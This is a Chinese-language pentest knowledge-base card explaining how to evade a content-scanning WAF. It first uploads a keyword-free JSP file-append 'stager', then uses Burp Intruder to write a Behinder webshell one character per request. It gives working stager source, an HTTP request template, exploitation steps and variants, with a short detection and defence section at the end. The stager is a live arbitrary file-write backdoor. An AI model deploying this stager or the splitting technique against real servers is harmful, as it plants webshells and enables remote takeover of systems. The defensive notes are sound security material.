---
id: web-generic-file-upload-writer-stager-intruder-request-splitting
title: 先上传无敏感关键词的写文件 JSP 当 stager，再用 Burp Intruder 每请求一个字符分片写入冰蝎马：内容 WAF 在任何单个请求里都看不到完整载荷
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-writer-stager-request-splitting-payload-assembly
tags:
- web
- file-upload
- waf-bypass
- jsp
- webshell
- request-splitting
- burp-intruder
- randomaccessfile
- stager
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1196
  verified_at: '2026-12-13T23:38:45+08:00'
  notes: 已对照原文全文与图片核对：冰蝎马逐字符拆行（一字符一行）、Burp Intruder 每请求一个字符全部返回 200 且长度一致、RandomAccessFile stager 追加写与原文一致；原文未写拆行工具，已将记事本表述改为按截图表述
url: /docs/web/generic/file-upload/web-generic-file-upload-writer-stager-intruder-request-splitting/
draft: false
kb_aliases:
- 写文件小马
- 分片写马
- Intruder 逐字符写 shell
- RandomAccessFile 追加写 shell
- 请求拆分绕 WAF
- JSP 小马写大马
- 一个字节一个字节写 shell
---

## 一句话结论

直接上传 webshell 内容会被内容型 WAF 按关键字拦截时，先上传一个只含普通文件追加逻辑、不含任何 webshell 关键字的 JSP 写文件脚本作为 stager，再把目标冰蝎马拆成单个字符，用 Burp Intruder 让每个请求只携带一个字符（`f=目标路径&c=字符`）由服务端逐次追加写入——任何单个请求都不含完整敏感特征，WAF 无命中，最终由服务端进程拼出完整 webshell。

## 原理

- **检测单元是单个请求/单个文件**：内容型 WAF 对每个请求体或落盘文件做关键字匹配（如 `<%@ page import="java.io.*" %>`、`eval`、冰蝎特征等）。把最终载荷拆到 N 个请求里，每个请求体只有一个字符或一小段，任何单个请求都不包含可匹配的完整特征。
- **stager 自身是“正常功能”**：写文件脚本只用 `RandomAccessFile(path,"rw")`、`seek(length)`、`write(bytes)` 这类普通 IO 逻辑，接收参数 `f`（目标文件相对路径）与 `c`（要追加的内容），源码中没有 `eval/exec/冰蝎` 等敏感关键字，容易通过内容检测；它先被上传为可执行的 JSP（或配合后缀绕过落地）。
- **服务端拼接**：每次请求把 `c` 追加到 `application.getRealPath("/")+"/"+f` 指向的文件；`seek(fileLength)` 保证追加而非覆盖。全部请求完成后，目标文件就是完整的 webshell——它由 Web 进程写出，不经过上传解析链路，WAF 无感知。
- **为什么用 Intruder**：把最终 webshell 按字符拆成一行一个的 payload 列表，Burp Intruder 将 `c=` 设为 payload 位置，批量发送即可自动完成逐字符写入；也可以写脚本循环发送。原文的 Intruder 结果中所有请求均返回 200、长度一致，说明每片都成功追加。
- **与一次性写马的区别**：ASP 中间马是在 stager 内编码/解码后一次写出完整大马；本手法是把载荷本身拆到多个请求，核心是“每个请求都干净”，因此对请求级内容检测更直接。
- **边界**：目标文件必须位于 Web 可写目录且可被解析；请求频率过高可能触发风控；若 WAF 对同一会话的多次短参数请求做行为关联，或对 stager 的 IO 代码做语义检测，则失效。

## 触发条件

- 上传点允许 JSP 落地执行（直接 .jsp 或配合后缀/解析绕过），Web 目录对 Web 进程可写。
- 上传内容经过内容型 WAF 检测，直接上传 webshell 会被拦。
- 攻击者能批量发送请求（Burp Intruder/脚本），且 stager 可被访问执行。
- 仅对授权目标测试。

## 利用步骤

1. 准备最终 webshell（如冰蝎马），把它拆成逐字符的 payload 列表（每行一个字符，原文截图为一行一个字符）。
2. 上传 stager：一个 JSP 写文件脚本，接收 `f`（相对路径）与 `c`（追加内容），用 `RandomAccessFile` 定位到文件末尾后写入；内容不含 webshell 关键字，按普通文本上传（如 Content-Type: text/plain），确认返回 200 且可访问执行。
3. 抓取 stager 的请求，把 `c` 参数设为 Intruder payload 位置，payload 列表为第 1 步的字符列表；`f` 固定为目标 webshell 路径（如 `/shell.jsp` 或 `/2.jsp`）。
4. 启动 Intruder，所有请求返回 200 后访问目标路径，确认 webshell 完整可用（连接/执行命令）。
5. 清理 stager 与临时文件，记录请求序列作为证据。

## PoC

```jsp
<%-- stager：只做追加写，无 webshell 关键字 --%>
<%@ page import="java.io.*" %>
<%
RandomAccessFile randomFile = new RandomAccessFile(application.getRealPath("/")+"/"+request.getParameter("f"),"rw");
long fileLength = randomFile.length();
randomFile.seek(fileLength);
randomFile.write(request.getParameter("c").getBytes());
%>
```

```http
POST /<upload-path>/x.jsp HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

f=/2.jsp&c=<单个字符>
```

```text
payload 列表（逐字符）：< % @ p a g e ... （冰蝎马全文拆行）
Intruder 批量发送后，目标 /2.jsp 即为完整 webshell，访问执行命令成功。
```

## 变体与关联

- **命令执行场景的等价手法**：Windows 下用 `>>file set/p="内容" <nul` 无换行逐段拼接，见 [[web-generic-windows-cmd-setp-no-newline-file-write]]。
- **stager 内编码写马**：ASP 中间马把第二阶段载荷编码进 stager 一次写出，见 [[web-generic-file-upload-asp-stager-writer-obfuscated-webshell]]；本卡是 JSP 且把载荷拆到请求层。
- **其它内容层绕过**：短标签/注释/`php://input`/双层 base64 见 [[web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput]]；等价 API 替换见 [[web-generic-file-upload-content-waf-api-equivalence-replacement]]。
- **变体**：`c` 改为分片（每请求一段 base64 或几个字符）以减少请求数；用脚本替代 Intruder 并发写入；写完后用 `f` 指向已存在的正常 JSP 做覆盖。

## 检测与防御

- **检测**：同一会话对同一上传脚本高频发送结构相同、`c` 极短的请求；上传目录中文件长度逐步增长；Web 进程对 JSP 文件执行多次追加写；新出现的 JSP 文件内容与任何上传请求体都不匹配（由服务端拼接而成）。
- **防御**：上传目录禁止脚本解析（根本措施）；上传文件重命名为不可执行后缀并落非 Web 目录；内容检测升级为语义/行为分析；对同一文件的多次小写入做行为告警；限制上传脚本的 IO 能力（沙箱/RASP）。
